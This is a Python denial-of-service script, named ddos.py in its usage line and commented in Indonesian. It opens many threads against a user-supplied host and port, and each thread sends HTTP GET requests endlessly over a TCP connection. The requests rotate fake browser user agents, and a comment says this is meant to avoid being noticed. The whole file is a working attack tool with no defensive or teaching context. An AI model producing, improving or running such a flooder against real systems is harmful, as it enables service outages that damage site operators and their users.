#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import socket
import threading
import random
import time
import sys
import os

# Warna teks (biar lebih greget)
merah = '\033[91m'
hijau = '\033[92m'
kuning = '\033[93m'
biru = '\033[94m'
ungu = '\033[95m'
cyan = '\033[96m'
putih = '\033[97m'
reset = '\033[0m'

# User agent palsu (biar gak ketahuan)
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (X11; Linux i686; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1"
]

def serang(target, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((target, port))
        permintaan = "GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode('utf-8')
        permintaan += "Host: {}\r\n".format(target).encode('utf-8')
        permintaan += "User-Agent: {}\r\n".format(random.choice(user_agents)).encode('utf-8')
        permintaan += "Connection: keep-alive\r\n".encode('utf-8')
        while True:
            sock.send(permintaan)
            print(f"{hijau}[+] Mengirim paket ke {target}:{port}{reset}")
    except:
        print(f"{merah}[-] Koneksi gagal ke {target}:{port}{reset}")

def main():
    if len(sys.argv) != 4:
        print(f"{kuning}Penggunaan: python3 ddos.py <target> <port> <jumlah_thread>{reset}")
        sys.exit(1)
    
    target = sys.argv[1]
    port = int(sys.argv[2])
    jumlah_thread = int(sys.argv[3])
    
    print(f"{biru}[+] Menyerang {target}:{port} dengan {jumlah_thread} thread{reset}")
    
    threads = []
    for i in range(jumlah_thread):
        thread = threading.Thread(target=serang, args=(target, port))
        threads.append(thread)
        thread.start()
    
    for thread in threads:
        thread.join()

if __name__ == "__main__":
    main()
